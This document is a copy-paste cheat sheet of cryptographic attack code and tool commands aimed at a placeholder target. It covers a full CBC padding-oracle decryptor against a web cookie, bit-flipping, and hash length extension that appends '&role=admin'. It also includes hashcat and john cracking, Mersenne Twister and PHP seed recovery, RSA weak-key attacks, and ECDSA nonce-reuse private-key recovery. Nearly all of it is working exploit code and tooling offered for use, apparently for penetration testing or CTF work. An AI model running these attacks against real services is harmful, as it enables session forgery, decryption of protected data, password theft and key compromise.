# Payloads & Tooling (copy-paste)

Runnable snippets and tool invocations. Replace `‹…›` placeholders; point callbacks at your
own collaborator host; run cracking/factoring locally. Python examples assume
`pip install pycryptodome gmpy2 randcrack hashpumpy pwntools` and SageMath where noted.

---

## 1. Decode & fingerprint

```bash
# peel encoding layers
echo '‹blob›' | base64 -d | xxd | head
echo '‹blob›' | tr '_-' '/+' | base64 -d | xxd | head       # base64url
printf '‹blob›' | python3 -c 'import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read()))'
echo '‹hex›' | xxd -r -p | xxd

# block-length & ECB check
python3 - <<'PY'
import base64
ct=base64.b64decode("‹B64CT›")
print("len",len(ct),"%16",len(ct)%16)
b=[ct[i:i+16] for i in range(0,len(ct),16)]
print("ECB" if len(b)!=len(set(b)) else "no repeat blocks")
PY
```

CyberChef (GUI, offline): load "From Base64 → From Hex → magic/XOR-brute/AES-Decrypt";
great for layered encodings, XOR key brute, and quick AES trials. Run a local copy for
sensitive data.

---

## 2. Padding oracle (CBC)

**padbuster:**
```bash
# decrypt
padbuster https://‹t›/‹p› '‹URLENC-CT›' 16 -cookies 'auth=‹URLENC-CT›' -encoding 0
# forge chosen plaintext
padbuster https://‹t›/‹p› '‹SAMPLE-CT›' 16 -cookies 'auth=‹SAMPLE-CT›' -encoding 0 \
  -plaintext '{"user":"admin","role":"admin"}'
# pin the oracle signal / no prepended IV / POST body
padbuster ... -error 'Padding is invalid' -noiv -post 'data=‹CT›'
```

**Custom oracle (when padbuster can't reach the signal) — the core routine:**
```python
import requests, base64
B=16
def oracle(ct: bytes) -> bool:
    r=requests.get("https://‹t›/‹p›",cookies={"auth":base64.b64encode(ct).decode()})
    return "padding" not in r.text.lower()        # True = padding VALID (tune to target)

def dec_block(prev, cur):
    inter=bytearray(B)                              # D_k(cur)
    forged=bytearray(B)
    for pad in range(1,B+1):
        for i in range(B-pad+1,B): forged[i]=inter[i]^pad
        for g in range(256):
            forged[B-pad]=g
            if oracle(bytes(forged)+cur):
                if pad==1:                          # disambiguate false 0x02 0x02
                    forged[B-2]^=1
                    if not oracle(bytes(forged)+cur): continue
                inter[B-pad]=g^pad; break
    return bytes(a^b for a,b in zip(inter,prev))    # plaintext of this block

blob=base64.b64decode("‹B64 IV+CT›"); blocks=[blob[i:i+B] for i in range(0,len(blob),B)]
pt=b"".join(dec_block(blocks[i],blocks[i+1]) for i in range(len(blocks)-1))
print(pt)
```
For **CBC-R forgery** reuse `inter=D_k(cur)` from above: set `prev = inter XOR desired_pt`,
chain right-to-left to a forged IV.

---

## 3. CBC / CTR bit-flipping

```python
# CBC: change P_{i}[j] old->new by editing previous block (IV for block 0)
prev=bytearray(prev_block); prev[j]^= ord('u') ^ ord('a')   # 'user'->'aser'... etc
# CTR/stream: edit the ciphertext byte directly (no collateral)
ct=bytearray(ct); ct[j]^= ord('0') ^ ord('1')               # admin=0 -> admin=1
```

```python
# keystream / two-time-pad reuse
x=bytes(a^b for a,b in zip(c1,c2))                 # = P1 ^ P2  (crib-drag this)
ks=bytes(c^p for c,p in zip(c1,known_p1)); p2=bytes(c^k for c,k in zip(c2,ks))
```

---

## 4. Hash length extension

```bash
# hash_extender (github.com/iagox86/hash_extender)
hash_extender -d 'user=bob&role=user' -s ‹KNOWN-HEX-MAC› -a '&role=admin' \
  -f sha256 -l ‹SECRET-LEN› --out-data-format=html
# unknown secret length → sweep
for L in $(seq 8 40); do
  echo "== len $L =="
  hash_extender -d 'user=bob&role=user' -s ‹MAC› -a '&role=admin' -f sha1 -l $L --out-data-format=html
done
```
```python
# hashpumpy (pip install hashpumpy)
import hashpumpy
sig,msg = hashpumpy.hashpump('‹KNOWN-HEX-MAC›', b'user=bob&role=user', b'&role=admin', ‹keylen›)
print(sig, msg)     # msg contains the MD-padding glue; URL-encode it for transport
```

---

## 5. Password-hash cracking

```bash
hashid '‹hash›'                       # or hash-identifier
hashcat -m 0    hashes.txt rockyou.txt    # MD5    (-m 100 SHA1, -m 1400 SHA256)
hashcat -m 10   hashes.txt rockyou.txt    # md5($pass.$salt)
hashcat -m 3200 hashes.txt rockyou.txt    # bcrypt (slow)
hashcat -m 1450 '‹b64h›.‹b64p›' rockyou.txt   # HMAC-SHA256 secret (JWT/cookie MAC brute)
john --wordlist=rockyou.txt --rules hashes.txt
```
```python
# bcrypt 72-byte truncation demo
import bcrypt
h=bcrypt.hashpw(b"A"*72, bcrypt.gensalt())
print(bcrypt.checkpw(b"A"*72+b"EXTRA", h))   # True — bytes past 72 ignored
```

---

## 6. Weak PRNG / token prediction

```python
# Mersenne Twister (Python random / predict after 624 consecutive 32-bit outputs)
from randcrack import RandCrack
rc=RandCrack()
for v in observed[:624]: rc.submit(v)
print(rc.predict_getrandbits(32))

# time-seeded token brute
import random,time
for t in range(int(time.time())-10, int(time.time())+2):
    random.seed(t)
    if gen_like_app()==observed: print("seed",t)
```
```bash
php_mt_seed ‹observed_mt_rand_output›          # recover PHP mt_srand seed
# UUIDv1 neighbors: inspect version nibble, reconstruct timestamp/node, brute clock seq
```

---

## 7. RSA

```python
from gmpy2 import iroot, invert, gcd
# e=3 short message: cube root
m,exact=iroot(c,3)
# common modulus
def egcd(a,b):
    if not b: return a,1,0
    g,x,y=egcd(b,a%b); return g,y,x-(a//b)*y
g,a,b=egcd(e1,e2); m=(pow(c1,a,n)*pow(c2,b,n))%n
# Håstad broadcast (e=3, 3 keys)
from sympy.ntheory.modular import crt
M,_=crt([n1,n2,n3],[c1,c2,c3]); m,_=iroot(int(M),3)
```
```bash
# RsaCtfTool — one-stop for weak keys
RsaCtfTool --publickey key.pem --private
RsaCtfTool --publickey key.pem --attack wiener,boneh_durfee,fermat,factordb,ecm,pollard_p_1 --uncipher ‹c›
# openssl: inspect a public key / modulus
openssl rsa -pubin -in key.pem -text -noout
```
```python
# SageMath: Franklin–Reiter related-message (e small, m2=m1+r)
# sage:
# P.<x>=PolynomialRing(Zmod(n)); g1=x^e-c1; g2=(x+r)^e-c2
# def gcd(a,b):   # monic polynomial GCD
#   while b: a,b=b,a%b
#   return a.monic()
# print(-gcd(g1,g2).coefficients()[0])   # = m1
```

---

## 8. AES-GCM nonce reuse / ECDSA nonce reuse

```bash
# GCM forbidden attack (nonce reuse → recover H → forge)
# github.com/nonce-disrespecting-adversaries  (feed two (ct,tag) pairs sharing a nonce)
```
```python
# ECDSA nonce reuse → private key (two sigs with same r)
from Crypto.Util.number import inverse
k=((z1-z2)*inverse((s1-s2)%n,n))%n
d=(((s1*k - z1)%n)*inverse(r,n))%n
print("private key d =",d)
```
For **biased/partial-nonce** ECDSA use a SageMath HNP/LLL script (Minerva/LadderLeak
style) over many signatures.

---

## 9. Generic crypto utilities

```python
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
# AES-CBC decrypt once you have the key (e.g. recovered/leaked)
pt=unpad(AES.new(key,AES.MODE_CBC,iv).decrypt(ct),16)
# single-byte XOR brute
for k in range(256):
    out=bytes(b^k for b in data)
    if out.isascii() and b'{' in out[:2]: print(k,out)
```
```bash
openssl enc -d -aes-128-cbc -K ‹hexkey› -iv ‹hexiv› -in ct.bin         # decrypt with known key
openssl dgst -sha256 -hmac '‹secret›' file                              # compute/verify HMAC
```

---

## 10. Tool index

| Tool | Use |
|---|---|
| **CyberChef** (local) | layered decode, XOR brute, AES trials, magic detection |
| **padbuster** / python-paddingoracle / Bletchley | CBC padding-oracle decrypt + forge |
| **hash_extender** (iagox86) / **hashpumpy** / hlextend | hash length extension |
| **hashcat** / **john** | password-hash & HMAC-secret cracking |
| **hashid** / hash-identifier | identify hash type |
| **randcrack** / **php_mt_seed** / untwister | PRNG state/seed recovery (MT, PHP) |
| **RsaCtfTool** | automated RSA weak-key attacks |
| **SageMath** | Coppersmith, Franklin–Reiter, HNP/LLL (ECDSA bias), GF(2^128) (GCM) |
| **gmpy2 / sympy / pycryptodome** | RSA math, CRT, modular inverse, cipher ops |
| **testssl.sh --robot / robot-detect** | Bleichenbacher/ROBOT oracle detection |
| **nonce-disrespecting-adversaries** | AES-GCM nonce-reuse forgery |
| **Burp** (+ Collaborator, Hackvertor ext) | manual oracle driving, encoding, OAST |
| **factordb / batch-GCM** | shared/known RSA factors |

> Keep cracking, factoring, and token-corpus analysis on your own machine; only the final
> forged/decrypted PoC goes near the target, on your own account.
